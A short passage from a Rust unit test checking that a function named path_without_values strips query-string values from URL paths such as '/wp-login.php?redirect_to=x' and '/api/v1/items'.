        assert_eq!(path_without_values("/wp-login.php?redirect_to=x"), "/wp-login.php?redirect_to=");
        assert_eq!(path_without_values("/api/v1/items"), "/api/v1/items");
    }
}
